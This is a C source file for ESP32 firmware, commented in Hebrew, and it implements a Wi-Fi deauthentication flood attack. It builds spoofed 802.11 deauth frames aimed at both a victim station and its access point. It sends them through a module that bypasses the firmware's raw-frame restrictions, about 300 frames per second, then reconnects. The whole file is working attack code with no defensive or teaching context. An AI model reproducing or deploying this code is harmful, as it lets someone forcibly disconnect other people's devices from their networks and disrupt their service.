#include "attack.h"
#include "wsl_bypasser.h"
#include <string.h>
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "esp_log.h"
#include "esp_wifi.h"
#include "esp_wifi_types.h"
#include "wifi_connect.h" 

static const char *TAG = "ATTACK_CORE";

// פונקציה לבניית Packet (Deauth Frame)
static void fill_deauth_frame(uint8_t *buf, uint8_t *target_mac, uint8_t *source_mac, uint8_t *bssid, uint16_t reason) {
    buf[0] = 0xC0; // Frame Control: Deauthentication
    buf[1] = 0x00; 
    buf[2] = 0x3A; // Duration
    buf[3] = 0x01;
    memcpy(buf + 4, target_mac, 6);   // Destination (הקורבן)
    memcpy(buf + 10, source_mac, 6);  // Source (הראוטר המזויף)
    memcpy(buf + 16, bssid, 6);       // BSSID
    buf[22] = 0x00; // Sequence Number
    buf[23] = 0x00;
    buf[24] = (uint8_t)reason;        // Reason Code
    buf[25] = (uint8_t)(reason >> 8);
}

void attack_dos_start(attack_target_t *target, int duration_seconds) {
    ESP_LOGW(TAG, "Initiating Attack Protocol (WSL Bypass Mode)...");

    // 1. מניעת התחברות אוטומטית ע"י ה-Event Handler
    g_is_attacking = true;

    // 2. ניתוק יזום כדי לשחרר את הרדיו להזרקת מנות
    esp_wifi_disconnect();
    vTaskDelay(pdMS_TO_TICKS(1000)); 

    // 3. מעבר לערוץ המטרה (חובה כדי שהמכשיר ישמע את הניתוק)
    if (target->channel > 0 && target->channel <= 14) {
        esp_wifi_set_channel(target->channel, WIFI_SECOND_CHAN_NONE);
        ESP_LOGI(TAG, "Locked on Channel: %d", target->channel);
    }

    // הכנת חבילות הניתוק
    uint8_t pkt_to_sta[26];
    uint8_t pkt_to_ap[26];
    fill_deauth_frame(pkt_to_sta, target->target_mac, target->ap_mac, target->ap_mac, 7);
    fill_deauth_frame(pkt_to_ap, target->ap_mac, target->target_mac, target->ap_mac, 7);

    ESP_LOGI(TAG, "Injecting Deauth Frames via WSL Bypasser...");

    int total_sent = 0;
    // לולאת זמן בשניות
    for (int sec = 0; sec < duration_seconds; sec++) {
        
        // בכל שנייה נבצע 10 מחזורי שידור
        for (int step = 0; step < 10; step++) {
            // בכל מחזור נשלח 15 מנות (Flood)
            for(int k = 0; k < 15; k++) { 
                wsl_bypasser_send_raw_frame(pkt_to_sta, sizeof(pkt_to_sta));
                wsl_bypasser_send_raw_frame(pkt_to_ap, sizeof(pkt_to_ap));
                total_sent += 2;
            }
            // השהיה קצרה בין צרורות כדי לא לקרוס
            vTaskDelay(pdMS_TO_TICKS(100)); 
        }

        // הדפסת לוג פעם בשנייה כדי שתראה התקדמות ב-CMD
        ESP_LOGI(TAG, "Attack in progress: %d/%d sec | Packets sent: %d", 
                 sec + 1, duration_seconds, total_sent);
    }

    ESP_LOGW(TAG, "Attack Finished. Total Packets Injected: %d", total_sent);

    // 4. חזרה לשגרה: ביטול דגל ההתקפה וחיבור מחדש
    g_is_attacking = false;
    ESP_LOGI(TAG, "Reconnecting to Network...");
    esp_wifi_connect();
    
    // המתנה לחיבור יציב
    int retry = 0;
    while (retry < 50) {
        wifi_ap_record_t info;
        if (esp_wifi_sta_get_ap_info(&info) == ESP_OK) {
            ESP_LOGI(TAG, "Network Reconnected successfully!");
            break;
        }
        vTaskDelay(pdMS_TO_TICKS(200));
        retry++;
    }
}